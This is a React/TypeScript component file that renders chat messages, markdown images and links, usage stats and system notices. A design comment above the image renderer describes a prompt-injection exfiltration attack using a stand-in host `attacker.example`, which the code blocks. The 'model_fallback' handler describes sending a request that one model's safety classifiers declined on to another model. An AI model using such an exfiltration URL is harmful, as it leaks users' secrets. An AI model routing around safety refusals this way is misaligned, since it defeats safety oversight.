/**
 * Message component for displaying individual chat messages
 */

import React, { useState, useRef, useCallback } from 'react';
import { RichMarkdown } from './RichMarkdown';
import { Copy, Check } from 'lucide-react';
import { formatTimestamp, formatNumber } from '../utils/formatters';
import { getModelDisplayName } from '../constants/models';
import { API_BASE_URL } from '../api/config';
import { conversationSource, fileDownloadUrl, projectSource, autoprojectSource, type FileSource } from '../api/fileApi';
import { isWorkspaceRef, parseWorkspaceRef, type WorkspaceRef } from '../utils/workspaceRefs';
import type { MessageContent, ToolUseMessage as ToolUseMessageType, ToolResultMessage as ToolResultMessageType, StatsMessage as StatsMessageType, ErrorMessage as ErrorMessageType, InterruptedMessage as InterruptedMessageType, ActionRequestMessage as ActionRequestMessageType, ConnectRequestMessage as ConnectRequestMessageType, CompactionMessage as CompactionMessageType, ModelFallbackMessage as ModelFallbackMessageType, RoutineNudgeMessage as RoutineNudgeMessageType, AutoProjectQuestionTranscriptMessage, AutoProjectNudgeMessage as AutoProjectNudgeMessageType, ComposerAttachmentRef } from '../api/types';
import { ToolUseMessage } from './ToolUseMessage';
import { ActionRequestMessage } from './ActionRequestMessage';
import { ConnectRequestMessage } from './ConnectRequestMessage';
import { AutoProjectQuestionMessage } from './autoprojects/AutoProjectQuestionMessage';
import { webSocketManager } from '../services/WebSocketManager';
import './Message.css';

interface MessageProps {
  role: 'user' | 'assistant';
  content: string;
  timestamp: string;
  model?: string;
  attachments?: ComposerAttachmentRef[];
  conversationId?: string;
  onOpenAttachment?: (att: ComposerAttachmentRef) => void;
  /** Failed-send state for an optimistic user bubble (see api/types.ts). */
  sendFailed?: 'not_connected' | 'unconfirmed';
  onRetrySend?: () => void;
  onDiscardSend?: () => void;
}

const SEND_FAILED_TEXT: Record<'not_connected' | 'unconfirmed', string> = {
  not_connected: 'Not sent: no connection to the server.',
  unconfirmed: 'Not sent: the server did not confirm receiving this message.',
};

interface ErrorBubbleProps {
  error: string;
  stacktrace?: string;
}

/**
 * Error bubble component - displays errors inline as expandable red bubbles
 */
function ErrorBubble({ error, stacktrace }: ErrorBubbleProps) {
  const [isExpanded, setIsExpanded] = useState(false);

  return (
    <div className="message error-bubble">
      <div className="error-bubble-header" onClick={() => setIsExpanded(!isExpanded)}>
        <svg
          className="error-bubble-icon"
          width="16"
          height="16"
          viewBox="0 0 20 20"
          fill="none"
          xmlns="http://www.w3.org/2000/svg"
        >
          <path
            d="M10 18C14.4183 18 18 14.4183 18 10C18 5.58172 14.4183 2 10 2C5.58172 2 2 5.58172 2 10C2 14.4183 5.58172 18 10 18Z"
            stroke="currentColor"
            strokeWidth="2"
          />
          <path d="M10 6V10" stroke="currentColor" strokeWidth="2" strokeLinecap="round" />
          <path d="M10 14H10.01" stroke="currentColor" strokeWidth="2" strokeLinecap="round" />
        </svg>
        <span className="error-bubble-summary">There was an error</span>
        <svg
          className="error-bubble-chevron"
          width="12"
          height="12"
          viewBox="0 0 12 12"
          fill="none"
          xmlns="http://www.w3.org/2000/svg"
          style={{ transform: isExpanded ? 'rotate(180deg)' : 'rotate(0deg)' }}
        >
          <path d="M3 4.5L6 7.5L9 4.5" stroke="currentColor" strokeWidth="2" strokeLinecap="round" />
        </svg>
      </div>
      {isExpanded && (
        <div className="error-bubble-details">
          <pre>{error}</pre>
          {stacktrace && (
            <>
              <div className="error-bubble-stacktrace-label">Stack trace:</div>
              <pre>{stacktrace}</pre>
            </>
          )}
        </div>
      )}
    </div>
  );
}

/**
 * Copy plain text to the clipboard, falling back to execCommand('copy') over
 * non-HTTPS origins and finally selecting `fallbackEl` for manual Ctrl/Cmd+C.
 */
async function writeTextToClipboard(text: string, fallbackEl: HTMLElement): Promise<boolean> {
  if (navigator.clipboard?.writeText) {
    try {
      await navigator.clipboard.writeText(text);
      return true;
    } catch {
      // Fall through to legacy copy / selection fallback.
    }
  }
  const textarea = document.createElement('textarea');
  textarea.value = text;
  textarea.setAttribute('readonly', '');
  textarea.style.position = 'fixed';
  textarea.style.opacity = '0';
  document.body.appendChild(textarea);
  textarea.select();
  let ok = false;
  try {
    ok = typeof document.execCommand === 'function' && document.execCommand('copy');
  } catch {
    ok = false;
  } finally {
    document.body.removeChild(textarea);
  }
  if (!ok) {
    const selection = window.getSelection();
    if (selection) selection.selectAllChildren(fallbackEl);
  }
  return ok;
}

/**
 * CopyablePre component - wraps markdown preformatted/code blocks with a
 * hover-revealed copy button that stays pinned to the visible top-right corner
 * while scrolling tall blocks.
 */
export function CopyablePre({
  children,
  node,
  ...props
}: React.HTMLAttributes<HTMLPreElement> & { node?: unknown }) {
  void node;
  const [copied, setCopied] = useState(false);
  const copyTimeoutRef = useRef<number | null>(null);
  const preRef = useRef<HTMLPreElement>(null);

  React.useEffect(() => {
    return () => {
      if (copyTimeoutRef.current) clearTimeout(copyTimeoutRef.current);
    };
  }, []);

  const handleCopy = useCallback(() => {
    const pre = preRef.current;
    if (!pre) return;

    // CommonMark appends a single trailing newline to fenced code blocks;
    // strip just that one so pasting a command does not auto-execute it,
    // while preserving indentation and intentional blank lines.
    const sourceEl = pre.querySelector('code') ?? pre;
    const text = (sourceEl.textContent ?? '').replace(/\n$/, '');

    void writeTextToClipboard(text, sourceEl).then((ok) => {
      if (!ok) return;
      setCopied(true);
      if (copyTimeoutRef.current) clearTimeout(copyTimeoutRef.current);
      copyTimeoutRef.current = window.setTimeout(() => {
        setCopied(false);
      }, 2000);
    });
  }, []);

  return (
    <div className="pre-copy-wrapper">
      <div className="pre-copy-overlay">
        <button
          type="button"
          className={`pre-copy-btn${copied ? ' copied' : ''}`}
          onClick={handleCopy}
          title={copied ? 'Copied!' : 'Copy to clipboard'}
          aria-label={copied ? 'Copied!' : 'Copy to clipboard'}
        >
          {copied ? <Check size={14} /> : <Copy size={14} />}
        </button>
      </div>
      <pre ref={preRef} {...props}>{children}</pre>
    </div>
  );
}

/**
 * CopyableTable component - wraps markdown tables with a hover copy button
 * that copies table data as TSV (tab-separated values) to clipboard.
 */
export function CopyableTable({ children, ...props }: React.HTMLAttributes<HTMLTableElement>) {
  const [copied, setCopied] = useState(false);
  const copyTimeoutRef = useRef<number | null>(null);
  const tableRef = useRef<HTMLTableElement>(null);

  // Cleanup timeout on unmount
  React.useEffect(() => {
    return () => {
      if (copyTimeoutRef.current) clearTimeout(copyTimeoutRef.current);
    };
  }, []);

  const handleCopy = useCallback(() => {
    const table = tableRef.current;
    if (!table) return;

    const rows = table.querySelectorAll('tr');
    const tsvLines: string[] = [];
    rows.forEach((row) => {
      const cells = row.querySelectorAll('th, td');
      const cellTexts: string[] = [];
      cells.forEach((cell) => {
        const text = (cell.textContent || '').replace(/\t/g, ' ').replace(/\n/g, ' ');
        cellTexts.push(text);
      });
      tsvLines.push(cellTexts.join('\t'));
    });
    const tsvData = tsvLines.join('\n');

    const htmlData = table.outerHTML;
    navigator.clipboard.write([
      new ClipboardItem({
        'text/plain': new Blob([tsvData], { type: 'text/plain' }),
        'text/html': new Blob([htmlData], { type: 'text/html' }),
      }),
    ]).then(() => {
      setCopied(true);
      if (copyTimeoutRef.current) clearTimeout(copyTimeoutRef.current);
      copyTimeoutRef.current = window.setTimeout(() => {
        setCopied(false);
      }, 2000);
    }).catch((err) => {
      console.error('Failed to copy table data:', err);
    });
  }, []);

  return (
    <div className="table-copy-wrapper">
      <button
        className={`table-copy-btn${copied ? ' copied' : ''}`}
        onClick={handleCopy}
        title={copied ? 'Copied!' : 'Copy table as TSV'}
      >
        {copied ? <Check size={14} /> : <Copy size={14} />}
      </button>
      <table ref={tableRef} {...props}>{children}</table>
    </div>
  );
}

/**
 * Context giving the shared markdown renderer the file spaces its
 * references resolve against, plus an optional click-to-open handler. A
 * context (rather than a components-factory taking conversationId) keeps
 * `markdownComponents` a stable module constant, so the React.memo on
 * MessageContentRenderer still holds.
 *
 * Two kinds of reference resolve to a space's cookie-authed files/download
 * route:
 * - a bare relative path (`![alt](chart.png)`, `[r](reports/q3.pdf)`)
 *   resolves against the host's own space: `conversationId`, else
 *   `projectId`, else `autoprojectId` (one is set by the FileViewerModal .md
 *   preview of a Project files / AutoProject files entry);
 * - a space reference in the file tools' grammar (utils/workspaceRefs.ts)
 *   resolves against its own id: `chat://` against `conversationId`,
 *   `proj://` against `projectId`, `autoproject://` against `autoprojectId`. Without that
 *   id it resolves nothing: the link keeps its href as written, the image
 *   shows as a missing ref and is never fetched.
 *
 * `assetBase` switches image resolution to a Quest Doc's asset store (the
 * doc viewer sets it to `docAssetBase(docId)`): `assets/<name>` maps to
 * `<assetBase>/<name>`, every other relative src is a missing ref, and the
 * space ids are ignored. Link hrefs of the `assets/<name>` form resolve the
 * same way (other hrefs are untouched).
 *
 * A resolved link's href is the download URL (copy-link and modifier
 * clicks still work), and a plain click -- like a click on a resolved
 * image -- hands the path and its space to `onOpenFile` (the host's in-app
 * viewer) when set.
 */
export interface MarkdownWorkspaceContextValue {
  /** The conversation workspace: bare paths and `chat://` refs. */
  conversationId?: string;
  /**
   * A project's shared workspace: `proj://` refs, and bare paths when no
   * `conversationId` is set (the FileViewerModal .md preview of a Project
   * Files entry). A project conversation sets it beside `conversationId`.
   */
  projectId?: string;
  /**
   * An AutoProject's workspace: `autoproject://` refs, and bare paths when neither
   * `conversationId` nor `projectId` is set (the .md preview of an AutoProject files
   * entry). An AutoProject run's markdown sets it beside the run's `conversationId`.
   */
  autoprojectId?: string;
  assetBase?: string;
  /**
   * Open a workspace file in the host's viewer: inline images on click,
   * resolved links on a plain click. `source` is the space the path is in.
   */
  onOpenFile?: (workspacePath: string, filename: string, source: FileSource) => void;
}

export const MarkdownWorkspaceContext = React.createContext<MarkdownWorkspaceContextValue>({});

/** Absolute URLs: any scheme (http:, data:, blob:, ...) or protocol-relative //. */
const EXTERNAL_SRC_RE = /^(?:[a-z][a-z0-9+.-]*:|\/\/)/i;

/**
 * A Quest Doc image reference: exactly one segment under `assets/`. A
 * leading dot is refused like the server's asset-name check does (and so
 * `.`/`..` can never re-target the URL).
 */
const DOC_ASSET_SRC_RE = /^assets\/([^/.][^/]*)$/;

/**
 * A relative markdown destination as a workspace path: percent-decoded
 * (markdown destinations arrive encoded), with a leading "./", "/" and
 * "workspace/" dropped.
 */
function normalizeMarkdownPath(src: string): string {
  let path = src;
  try {
    path = decodeURIComponent(src);
  } catch {
    // Malformed escape: keep the raw string.
  }
  return path.replace(/^\.\//, '').replace(/^\/+/, '').replace(/^workspace\//, '');
}

/** The doc asset route for an `assets/<name>` path, else null. */
function docAssetUrl(path: string, assetBase: string): string | null {
  const asset = DOC_ASSET_SRC_RE.exec(path);
  return asset ? `${assetBase}/${encodeURIComponent(asset[1])}` : null;
}

/** The space a bare relative path resolves against (see the context doc). */
function bareSource(ctx: MarkdownWorkspaceContextValue): FileSource | null {
  if (ctx.conversationId) return conversationSource(ctx.conversationId);
  if (ctx.projectId) return projectSource(ctx.projectId);
  if (ctx.autoprojectId) return autoprojectSource(ctx.autoprojectId);
  return null;
}

/**
 * The space a `chat://` / `proj://` / `autoproject://` reference names, when
 * the context knows its id.
 */
function refSource(ref: WorkspaceRef, ctx: MarkdownWorkspaceContextValue): FileSource | null {
  switch (ref.scheme) {
    case 'chat':
      return ctx.conversationId ? conversationSource(ctx.conversationId) : null;
    case 'proj':
      return ctx.projectId ? projectSource(ctx.projectId) : null;
    case 'autoproject':
      return ctx.autoprojectId ? autoprojectSource(ctx.autoprojectId) : null;
  }
}

/** A reference resolved to a file of some space. */
interface ResolvedWorkspaceFile {
  source: FileSource;
  path: string;
}

/**
 * Resolve a link href or image src outside a doc: a space reference
 * against its own id, a bare relative path against the host's space.
 * `unresolved` is a space reference whose id the context lacks; `external`
 * an absolute URL (or `#anchor` for links); `none` a bare path with no space.
 */
function resolveWorkspaceFile(
  ref: string,
  ctx: MarkdownWorkspaceContextValue,
): ResolvedWorkspaceFile | 'unresolved' | 'external' | 'none' {
  const spaceRef = parseWorkspaceRef(ref);
  if (spaceRef) {
    const source = refSource(spaceRef, ctx);
    return source && spaceRef.path ? { source, path: spaceRef.path } : 'unresolved';
  }
  if (EXTERNAL_SRC_RE.test(ref)) return 'external';
  const source = bareSource(ctx);
  const path = normalizeMarkdownPath(ref);
  return source && path ? { source, path } : 'none';
}

function fileName(path: string): string {
  return path.split('/').pop() || path;
}

/**
 * Markdown `img` renderer: workspace-relative srcs and space references
 * (`autoproject://chart.png`) are rewritten to the cookie-authed files/download
 * endpoint of their space (MarkdownWorkspaceContext), so the model can
 * embed workspace images inline with plain markdown. Inside a doc
 * (`assetBase` set) only `assets/<name>` srcs resolve, to the doc's
 * cookie-authed asset route.
 *
 * External srcs are NEVER auto-fetched: an `<img>` fires its request the
 * moment the transcript renders, so a prompt-injected reply embedding
 * `https://attacker.example/p.png?<secret>` would exfiltrate data with no
 * user interaction. They degrade to a plain click-through link instead
 * (the same user-initiated exposure ordinary markdown links already have).
 * Workspace routes are same-origin and the user's own, so loading those is
 * safe; a space reference the context cannot resolve is a missing ref.
 */
function MarkdownImage({ src, alt }: React.ImgHTMLAttributes<HTMLImageElement>) {
  const ctx = React.useContext(MarkdownWorkspaceContext);
  const { assetBase, onOpenFile } = ctx;
  // Track the failing URL rather than a boolean: during streaming an image
  // ref can render with a truncated src that 404s, then re-render complete.
  const [failedSrc, setFailedSrc] = useState<string | null>(null);

  if (!src || typeof src !== 'string') return null;

  let url: string | null = null;
  let file: ResolvedWorkspaceFile | null = null;
  let label: string;
  if (assetBase) {
    // A doc resolves no space references: they show as missing refs.
    if (isWorkspaceRef(src)) {
      label = src;
    } else if (EXTERNAL_SRC_RE.test(src)) {
      return <ExternalImageLink src={src} alt={alt} />;
    } else {
      label = normalizeMarkdownPath(src);
      url = docAssetUrl(label, assetBase);
    }
  } else {
    const resolved = resolveWorkspaceFile(src, ctx);
    if (resolved === 'external') return <ExternalImageLink src={src} alt={alt} />;
    if (typeof resolved === 'object') {
      file = resolved;
      label = resolved.path;
      url = fileDownloadUrl(resolved.source, resolved.path);
    } else {
      label = resolved === 'unresolved' ? src : normalizeMarkdownPath(src);
    }
  }

  if (!url || failedSrc === url) {
    return (
      <code className="markdown-image-missing" title={label}>
        {alt || label}
      </code>
    );
  }

  const img = <img src={url} alt={alt || ''} loading="lazy" onError={() => setFailedSrc(url)} />;
  if (!onOpenFile || !file) return img;
  const { source, path } = file;
  const filename = fileName(path);
  return (
    <button
      type="button"
      className="markdown-image-button"
      onClick={() => onOpenFile(path, filename, source)}
      title={`Open ${filename}`}
    >
      {img}
    </button>
  );
}

/** An external image src, shown as a click-through link instead of loaded. */
function ExternalImageLink({ src, alt }: { src: string; alt?: string }) {
  return (
    <a href={src} target="_blank" rel="noopener noreferrer" className="markdown-image-external">
      {alt || src}
    </a>
  );
}

/**
 * Markdown `a` renderer: every link opens in a new tab. Inside a doc
 * (`assetBase` set) a relative `assets/<name>` href -- e.g. a link to an
 * attached image or file -- resolves to the doc's asset route by the same
 * rule as images; every other href is left as written.
 *
 * Outside a doc, a relative href (`[note](note.txt)`, `[r](reports/q3.pdf)`)
 * and a space reference (`[notes](autoproject://notes.md)`) are workspace paths,
 * resolved like image srcs: the href becomes the cookie-authed
 * files/download URL of their space so copy-link and modifier-clicks still
 * work, and a plain click opens the file through `onOpenFile` instead of a
 * new tab when the host provides it. Absolute URLs, `#anchors` and space
 * references the context cannot resolve are left alone.
 */
function MarkdownLink({ children, href, ...props }: React.AnchorHTMLAttributes<HTMLAnchorElement>) {
  const ctx = React.useContext(MarkdownWorkspaceContext);
  const { assetBase, onOpenFile } = ctx;
  let resolved = href;
  let onClick: React.MouseEventHandler<HTMLAnchorElement> | undefined;
  if (typeof href === 'string' && href && !href.startsWith('#')) {
    if (assetBase) {
      if (!EXTERNAL_SRC_RE.test(href)) resolved = docAssetUrl(normalizeMarkdownPath(href), assetBase) ?? href;
    } else {
      const file = resolveWorkspaceFile(href, ctx);
      if (typeof file === 'object') {
        const { source, path } = file;
        resolved = fileDownloadUrl(source, path);
        if (onOpenFile) {
          onClick = (e) => {
            // Modifier / middle clicks keep the browser's own new-tab behaviour.
            if (e.button !== 0 || e.metaKey || e.ctrlKey || e.shiftKey || e.altKey) return;
            e.preventDefault();
            onOpenFile(path, fileName(path), source);
          };
        }
      }
    }
  }
  return (
    <a {...props} href={resolved} onClick={onClick} target="_blank" rel="noopener noreferrer">
      {children}
    </a>
  );
}

/**
 * The notice of a follow-up turn the server ran because a routine or an
 * AutoProject run ended without calling its completion tool: the text, the
 * time, and the exact prompt the model received in the tooltip. `kind`
 * names its classes (`message-<kind>-nudge`, `<kind>-nudge-*`, Message.css).
 */
function NudgeNotice({
  kind,
  message,
  text,
}: {
  kind: 'routine' | 'autoproject';
  message: RoutineNudgeMessageType | AutoProjectNudgeMessageType;
  text: string;
}) {
  return (
    <div className={`message-${kind}-nudge`} title={message.content || undefined}>
      <span className={`${kind}-nudge-icon`} aria-hidden="true">&#8635;</span>
      <span className={`${kind}-nudge-text`}>{text}</span>
      <span className={`${kind}-nudge-timestamp`}>
        {message.timestamp ? formatTimestamp(message.timestamp) : ''}
      </span>
    </div>
  );
}

/** Shared ReactMarkdown components prop for assistant messages */
export const markdownComponents = {
  a: MarkdownLink,
  img: MarkdownImage,
  pre: CopyablePre,
  table: ({ children, ...props }: React.HTMLAttributes<HTMLTableElement>) => (
    <CopyableTable {...props}>{children}</CopyableTable>
  ),
};

// Props for rendering any message content type
interface MessageContentProps {
  message: MessageContent;
  // For tool_use messages, optionally provide the corresponding result
  toolResult?: ToolResultMessageType;
  // Conversation id is forwarded to inline cards (e.g. ActionRequestMessage)
  conversationId?: string;
  // Model ID used for this message (resolved from stats)
  model?: string;
  // Open a user-message attachment in the in-app file viewer modal
  onOpenAttachment?: (att: ComposerAttachmentRef) => void;
}

export function Message({ role, content, timestamp, model, attachments, conversationId, onOpenAttachment, sendFailed, onRetrySend, onDiscardSend }: MessageProps) {
  const hasAttachments = role === 'user' && attachments && attachments.length > 0;
  return (
    <div className={`message ${role}${sendFailed ? ' send-failed' : ''}`}>
      {content && (
        <div className="message-content">
          {role === 'user' ? (
            content
          ) : (
            <RichMarkdown components={markdownComponents}>{content}</RichMarkdown>
          )}
        </div>
      )}
      {hasAttachments && (
        <div className="message-attachments">
          {attachments!.map((att) => {
            const downloadUrl = conversationId
              ? `${API_BASE_URL}/conversations/${conversationId}/files/download?path=${encodeURIComponent(att.workspace_path)}`
              : undefined;
            const thumb = (
              <img
                src={downloadUrl}
                alt={att.filename || 'attachment'}
                loading="lazy"
              />
            );
            const canOpen = !!(conversationId && onOpenAttachment);
            return (
              <div key={att.attachment_id} className="message-attachment-thumb">
                {canOpen ? (
                  <button
                    type="button"
                    className="message-attachment-thumb-button"
                    onClick={() => onOpenAttachment!(att)}
                    aria-label={`Open ${att.filename || 'attachment'}`}
                    title={att.filename || 'attachment'}
                  >
                    {thumb}
                  </button>
                ) : (
                  thumb
                )}
              </div>
            );
          })}
        </div>
      )}
      {sendFailed && (
        <div className="message-send-failed" role="alert">
          <span className="message-send-failed-text">{SEND_FAILED_TEXT[sendFailed]}</span>
          {onRetrySend && (
            <button type="button" className="message-send-failed-button" onClick={onRetrySend}>
              Retry
            </button>
          )}
          {onDiscardSend && (
            <button type="button" className="message-send-failed-button" onClick={onDiscardSend}>
              Discard
            </button>
          )}
        </div>
      )}
      {/* Hover-revealed timestamp (+ model for assistant replies), tucked under the bubble */}
      <div className="message-footer">
        <span className="message-timestamp">{formatTimestamp(timestamp)}</span>
        {role === 'assistant' && model && (
          <span className="message-footer-model">{getModelDisplayName(model)}</span>
        )}
      </div>
    </div>
  );
}

/**
 * Renders a MessageContent item based on its type.
 * Wrapped in React.memo to prevent re-renders of already-displayed messages
 * when the parent ChatPanel re-renders due to new streaming content.
 */
export const MessageContentRenderer = React.memo(function MessageContentRenderer({ message, toolResult, conversationId, model, onOpenAttachment }: MessageContentProps) {
  // Handle action_request messages
  if (message.type === 'action_request') {
    return (
      <ActionRequestMessage
        message={message as ActionRequestMessageType}
        conversationId={conversationId || ''}
      />
    );
  }

  // Inline connect card (request_service_connection)
  if (message.type === 'connect_request') {
    return <ConnectRequestMessage message={message as ConnectRequestMessageType} />;
  }

  // An AutoProject run's question to the user (ask_autoproject_question)
  if (message.type === 'autoproject_question') {
    return <AutoProjectQuestionMessage message={message as AutoProjectQuestionTranscriptMessage} />;
  }

  // Handle tool_use messages
  if (message.type === 'tool_use') {
    return (
      <ToolUseMessage
        toolUse={message as ToolUseMessageType}
        toolResult={toolResult}
      />
    );
  }

  // Handle tool_result messages - these are typically rendered as part of tool_use
  // but if standalone, show as a simple output block
  if (message.type === 'tool_result') {
    const resultMsg = message as ToolResultMessageType;
    return (
      <div className="message assistant">
        <div className="message-content">
          <pre style={{ margin: 0, whiteSpace: 'pre-wrap', wordBreak: 'break-word' }}>
            {resultMsg.tool_output}
          </pre>
        </div>
        <div className="message-footer">
          <span className="message-timestamp">{formatTimestamp(resultMsg.timestamp)}</span>
          <span className="message-footer-model">Tool Result</span>
        </div>
      </div>
    );
  }

  // Handle stats messages - display usage statistics
  if (message.type === 'stats') {
    const statsMsg = message as StatsMessageType;
    const { stats } = statsMsg;
    const durationSecs = (stats.duration_ms / 1000).toFixed(1);
    const hasSubAgents = (stats.sub_agent_call_count ?? 0) > 0;
    const cachedTokens = stats.cached_tokens ?? 0;
    const hasCaching = cachedTokens > 0;
    const subAgentCached = stats.sub_agent_cached_tokens ?? 0;
    const hasNewInputTokens = stats.new_input_tokens !== undefined;
    const provider = stats.provider;

    // For the primary display, show only top-level new input when sub-agents are involved
    const topLevelNewInput = stats.top_level_new_input_tokens ?? stats.new_input_tokens;
    const topLevelOutput = stats.top_level_output_tokens ?? stats.output_tokens;
    const primaryNewInput = hasSubAgents ? topLevelNewInput : stats.new_input_tokens;
    const primaryOutput = hasSubAgents ? topLevelOutput : stats.output_tokens;

    // Build tooltip lines for provider-specific breakdown (top-level only)
    const tooltipLines: string[] = [];
    if (hasNewInputTokens && provider) {
      const tlInput = stats.top_level_input_tokens ?? stats.input_tokens;
      const tlCached = stats.top_level_cached_tokens ?? cachedTokens;
      const tlCacheCreation = stats.top_level_cache_creation_tokens ?? stats.cache_creation_tokens ?? 0;
      const tlCacheRead = stats.top_level_cache_read_tokens ?? stats.cache_read_tokens ?? 0;
      if (provider === 'gemini' || provider === 'openrouter') {
        // Both report input_tokens INCLUSIVE of the cached subset.
        tooltipLines.push(`Total input: ${formatNumber(tlInput)}`);
        tooltipLines.push(`Cached: ${formatNumber(tlCached)}`);
        tooltipLines.push(`New: ${formatNumber(primaryNewInput!)}`);
      } else if (provider === 'anthropic') {
        tooltipLines.push(`Non-cached input: ${formatNumber(tlInput)}`);
        tooltipLines.push(`Cache creation: ${formatNumber(tlCacheCreation)}`);
        tooltipLines.push(`Cache read: ${formatNumber(tlCacheRead)}`);
        tooltipLines.push(`New: ${formatNumber(primaryNewInput!)}`);
      }
    }

    // Build sub-agent tooltip
    const subTooltipLines: string[] = [];
    if (hasSubAgents && hasNewInputTokens) {
      const subNewInput = stats.sub_agent_new_input_tokens ?? stats.sub_agent_input_tokens ?? 0;
      subTooltipLines.push(`New input: ${formatNumber(subNewInput)}`);
      if (subAgentCached > 0) subTooltipLines.push(`Cached: ${formatNumber(subAgentCached)}`);
      subTooltipLines.push(`Output: ${formatNumber(stats.sub_agent_output_tokens ?? 0)}`);
      subTooltipLines.push(`Calls: ${stats.sub_agent_call_count}`);
    }

    return (
      <div className="message-stats">
        <div className="stats-container">
          {hasNewInputTokens ? (
            <span className="stats-tooltip-container">
              NEW INPUT {formatNumber(primaryNewInput!)}
              {tooltipLines.length > 0 && (
                <span className="stats-tooltip">{tooltipLines.join('\n')}</span>
              )}
            </span>
          ) : (
            <span>INPUT {formatNumber(stats.input_tokens)}{hasCaching && ` (${formatNumber(cachedTokens)} cached)`}</span>
          )}
          <span>OUTPUT {formatNumber(primaryOutput)}</span>
          <span>TIME {durationSecs}s</span>
          {stats.tool_calls > 0 && <span>TOOLS {stats.tool_calls}</span>}
        </div>
        {hasSubAgents && (
          <div className="stats-breakdown">
            <span className="stats-tooltip-container">
              SUBAGENTS {formatNumber(stats.sub_agent_new_input_tokens ?? stats.sub_agent_input_tokens ?? 0)} / {formatNumber(stats.sub_agent_output_tokens ?? 0)} ({stats.sub_agent_call_count} calls)
              {subTooltipLines.length > 0 && (
                <span className="stats-tooltip">{subTooltipLines.join('\n')}</span>
              )}
            </span>
          </div>
        )}
      </div>
    );
  }

  // Handle error messages - display as expandable red bubble
  if (message.type === 'error') {
    const errorMsg = message as ErrorMessageType;
    return <ErrorBubble error={errorMsg.error} stacktrace={errorMsg.stacktrace} />;
  }

  // Handle compaction markers - system row with the expandable summary the
  // model now sees in place of the compacted history
  if (message.type === 'compaction') {
    const compactionMsg = message as CompactionMessageType;
    const tokensBefore = compactionMsg.tokens_before_estimate;
    const tokensAfter = compactionMsg.tokens_after_estimate;
    const tokensLabel = tokensBefore != null && tokensAfter != null
      ? ` (~${formatNumber(tokensBefore)} → ~${formatNumber(tokensAfter)} tokens)`
      : '';
    return (
      <div className="message-compaction">
        <div className="compaction-row">
          <span className="compaction-icon" aria-hidden="true">&#10537;</span>
          <span className="compaction-text">
            Conversation compacted
            {compactionMsg.messages_summarized != null &&
              ` — ${compactionMsg.messages_summarized} older messages summarized`}
            {tokensLabel}
          </span>
          <span className="compaction-timestamp">
            {compactionMsg.timestamp ? formatTimestamp(compactionMsg.timestamp) : ''}
          </span>
        </div>
        {compactionMsg.summary && (() => {
          // The summary body is markdown; the trailing <preserved-records>
          // block is line-oriented (URLs, file lists, tool outputs) and
          // reads best in monospace. Split and render each accordingly.
          const fullText = compactionMsg.summary;
          const recordsIdx = fullText.indexOf('<preserved-records>');
          const mdPart = recordsIdx >= 0 ? fullText.slice(0, recordsIdx).trimEnd() : fullText;
          const recordsPart = recordsIdx >= 0
            ? fullText.slice(recordsIdx).replace(/\n\[END CONTEXT SUMMARY\]\s*$/, '')
            : '';
          return (
            <details className="compaction-details">
              <summary>Show the summary the model now sees</summary>
              <div className="compaction-summary">
                <div className="compaction-summary-md">
                  <RichMarkdown components={markdownComponents} highlight={false}>{mdPart}</RichMarkdown>
                </div>
                {recordsPart && (
                  <pre className="compaction-summary-records">{recordsPart}</pre>
                )}
              </div>
            </details>
          );
        })()}
      </div>
    );
  }

  // Handle refusal-fallback markers - the requested model's safety
  // classifiers declined mid-turn and a fallback model continued the
  // response (see refusal_fallback_models in chat/llm/config.py)
  if (message.type === 'model_fallback') {
    const fallbackMsg = message as ModelFallbackMessageType;
    const fromLabel = fallbackMsg.from_display || fallbackMsg.from_model || 'The requested model';
    const toLabel = fallbackMsg.to_display || fallbackMsg.to_model || 'a fallback model';
    const categoryLabel = fallbackMsg.category ? ` (${fallbackMsg.category})` : '';
    return (
      <div className="message-model-fallback">
        <span className="model-fallback-icon" aria-hidden="true">&#8644;</span>
        <span className="model-fallback-text">
          {fromLabel} declined this request via its safety classifiers{categoryLabel} — answered by {toLabel}
        </span>
        <span className="model-fallback-timestamp">
          {fallbackMsg.timestamp ? formatTimestamp(fallbackMsg.timestamp) : ''}
        </span>
      </div>
    );
  }

  // Handle routine-nudge notices - a routine run ended without calling
  // routine_completed and the server ran one follow-up turn asking the
  // model to verify its work and finish (see chat/routine_runs.py). The
  // exact text the model received is in the tooltip.
  if (message.type === 'routine_nudge') {
    return (
      <NudgeNotice
        kind="routine"
        message={message as RoutineNudgeMessageType}
        text="Routine run ended without calling routine_completed — asked the model to check its work and finish"
      />
    );
  }

  // Handle autoproject-nudge notices - an AutoProject run's turn ended without
  // complete_autoproject_run (or with its brief conflict unsettled) and the server
  // ran one follow-up turn asking the model to finish the run and hand off
  // (see chat/autoprojects/runs.py). The exact text the model received is in the
  // tooltip.
  if (message.type === 'autoproject_nudge') {
    return (
      <NudgeNotice
        kind="autoproject"
        message={message as AutoProjectNudgeMessageType}
        text="The update did not finish — asked the model to call complete_autoproject_run and hand off"
      />
    );
  }

  // Handle interrupted messages - display as system message
  if (message.type === 'interrupted') {
    const interruptedMsg = message as InterruptedMessageType;
    return (
      <div className="message-interrupted">
        <span className="interrupted-icon">&#9632;</span>
        <span className="interrupted-text">Response interrupted by user</span>
        <span className="interrupted-timestamp">{formatTimestamp(interruptedMsg.timestamp)}</span>
      </div>
    );
  }

  // Handle text messages (default)
  const textMsg = message as import('../api/types').Message;
  // Failed optimistic sends carry Retry / Discard; both act through the
  // WebSocket manager, which still holds the exact envelope to re-send.
  const sendFailed = textMsg.role === 'user' ? textMsg.send_failed : undefined;
  const clientSendId = textMsg.client_send_id;
  const canRecover = !!(sendFailed && conversationId && clientSendId);
  return (
    <Message
      role={textMsg.role}
      content={textMsg.content || ''}
      timestamp={textMsg.timestamp}
      model={model}
      attachments={textMsg.attachments}
      conversationId={conversationId}
      onOpenAttachment={onOpenAttachment}
      sendFailed={sendFailed}
      onRetrySend={canRecover ? () => webSocketManager.retryFailedSend(conversationId!, clientSendId!) : undefined}
      onDiscardSend={canRecover ? () => webSocketManager.discardFailedSend(conversationId!, clientSendId!) : undefined}
    />
  );
});
